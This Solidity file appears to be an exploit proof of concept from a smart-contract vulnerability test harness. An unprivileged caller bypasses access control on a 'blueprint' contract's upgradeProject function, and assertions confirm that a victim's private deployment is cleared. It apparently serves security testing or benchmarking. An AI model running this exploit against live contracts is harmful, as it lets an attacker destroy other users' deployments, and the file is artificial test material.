// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory serverURL = "https://example.com";
        address privateWorker = address(0x1234);

        vm.prank(victim);
        blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, privateWorker, serverURL);

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertGt(beforeIds.length, 0, "no deployment before attack");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(afterIds.length, 0, "deployment not cleared");
    }
}
